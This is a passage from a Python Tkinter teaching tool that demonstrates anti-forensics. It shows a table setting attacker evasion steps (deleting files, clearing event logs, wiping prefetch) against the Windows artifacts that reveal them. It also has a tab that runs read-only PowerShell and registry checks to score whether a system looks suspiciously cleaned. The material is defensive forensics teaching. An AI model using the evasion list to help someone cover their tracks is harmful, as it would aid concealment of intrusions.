            add("\n[!] ATTACKER EVASION vs FORENSIC RESILIENCE:")
            rows = [
                ("Delete file",        "MFT $I30 + $UsnJrnl persist",         "File name/time recoverable"),
                ("Clear recent files", "Prefetch unchanged",                   "Prefetch timestamp remains"),
                ("Clear event logs",   "NTFS journal records the deletion",    "Deletion is itself an artifact"),
                ("Wipe prefetch",      "AmCache.hve retains binary metadata",  "SHA1 + path stored"),
                ("Cover network",      "Router/proxy/ISP logs independent",    "External records survive"),
            ]
            add(f"\n  {'Evasion':<25} {'Countered by':<40} {'Residual'}")
            add("  " + "-" * 80)
            for e, c, r in rows:
                add(f"  {e:<25} {c:<40} {r}")
            add("\n[*] Tools: Plaso/Log2Timeline, Autopsy, Velociraptor, KAPE")

        ttk.Button(btn_frame, text="Show Correlation Analysis", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)

    # TAB 10: SYSTEM CLEANLINESS
    def create_clean_system_tab(self, parent):
        instr, out, btn_frame = self.create_output_widgets(parent)
        clear, add, run_cmd = self._make_helpers(out)

        instr.insert(
            tk.END,
            "Too-Clean System Analysis: Normal systems are naturally noisy. An overly clean "
            "system is itself suspicious. This runs real checks on event log density, temp "
            "files, prefetch, registry write times, and recent files, then scores the system.",
        )

        def demonstrate():
            clear()
            add("=" * 80)
            add("'TOO CLEAN' SYSTEM ANALYSIS")
            add("=" * 80)

            checks = []

            add("\n[*] CHECK 1 — Security event log entry count:\n")
            res = run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "try { (Get-EventLog -LogName Security).Count } catch { 0 }"],
                label="Security event log total entry count",
            )
            try:
                count = int(res.stdout.strip()) if res else 0
                verdict = "NORMAL" if count > 1000 else "LOW — suspicious"
                add(f"    Result: {count} entries  -> {verdict}")
                checks.append(("Security event count >1000", count > 1000, f"{count} entries"))
            except Exception:
                checks.append(("Security event count", False, "could not read"))

            add("\n[*] CHECK 2 — Temp directory file count:\n")
            run_cmd(
                ["cmd", "/c", f"dir /b %TEMP%"],
                label="dir %TEMP% — temp files present",
            )
            temp_dir = Path(os.environ.get("TEMP", "C:\\Temp"))
            temp_count = sum(1 for _ in temp_dir.iterdir()) if temp_dir.exists() else 0
            verdict = "NORMAL" if temp_count > 5 else "LOW — suspicious"
            add(f"    Result: {temp_count} items  -> {verdict}")
            checks.append(("Temp files >5", temp_count > 5, f"{temp_count} items"))

            add("\n[*] CHECK 3 — Prefetch file count:\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "(Get-ChildItem C:\\Windows\\Prefetch\\*.pf -ErrorAction SilentlyContinue).Count"],
                label="Prefetch *.pf count",
            )
            pf_dir = Path("C:\\Windows\\Prefetch")
            pf_count = len(list(pf_dir.glob("*.pf"))) if pf_dir.exists() else 0
            verdict = "NORMAL" if pf_count > 15 else "LOW — suspicious"
            add(f"    Result: {pf_count} .pf files  -> {verdict}")
            checks.append(("Prefetch entries >15", pf_count > 15, f"{pf_count} files"))

            add("\n[*] CHECK 4 — HKCU\\Software last write time:\n")
            try:
                import winreg
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software") as k:
                    last_write = winreg.QueryInfoKey(k)[2]
                mod = datetime.fromtimestamp(last_write)
                age_min = (datetime.now() - mod).total_seconds() / 60
                add(f"    [CMD] winreg.OpenKey HKCU\\Software -> QueryInfoKey[2] (last write FILETIME)")
                add(f"    Result: last modified {mod}  ({age_min:.0f} min ago)")
                verdict = "NORMAL" if age_min < 1440 else "STALE — unusual"
                add(f"    Verdict: {verdict}")
                checks.append(("Registry modified <24h", age_min < 1440, f"{age_min:.0f} min ago"))
            except Exception as e:
                add(f"    Could not read: {e}")

            add("\n[*] CHECK 5 — Shell Recent files count:\n")
            run_cmd(
                ["powershell", "-NoProfile", "-Command",
                 "(Get-ChildItem ([Environment]::GetFolderPath('Recent')) -ErrorAction SilentlyContinue).Count"],
                label="Shell:Recent folder file count",
            )
            recent_dir = Path(os.environ.get("APPDATA", "")) / "Microsoft\\Windows\\Recent"
            recent_count = len(list(recent_dir.glob("*"))) if recent_dir.exists() else 0
            verdict = "NORMAL" if recent_count > 5 else "LOW — suspicious"
            add(f"    Result: {recent_count} items  -> {verdict}")
            checks.append(("Recent files >5", recent_count > 5, f"{recent_count} items"))

            add("\n" + "=" * 80)
            add("VERDICT SUMMARY")
            add("=" * 80)
            add(f"\n  {'Check':<40} {'Result':<8} {'Detail'}")
            add("  " + "-" * 70)
            for name, passed, detail in checks:
                mark = "PASS" if passed else "FAIL"
                add(f"  {name:<40} {mark:<8} {detail}")

            score = sum(1 for _, p, _ in checks if p) / max(len(checks), 1) * 100
            add(f"\n  Score: {score:.0f}% of expected artifacts present")
            if score > 75:
                add("  -> System appears NORMAL")
            elif score > 40:
                add("  -> System appears PARTIALLY CLEANED")
            else:
                add("  -> System appears EXTENSIVELY CLEANED — strong anti-forensic indicator")

            add("\n[*] KEY LESSON:")
            add("  Absence of expected artifacts IS forensic evidence.")
            add("  Real systems are noisy — too clean = suspicious.")

        ttk.Button(btn_frame, text="Run Cleanliness Check", command=demonstrate).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="Clear Output", command=clear).pack(side=tk.LEFT, padx=5)


def main():
    root = tk.Tk()
    AntiForensicDemonstration(root)
    root.mainloop()


if __name__ == "__main__":
    main()
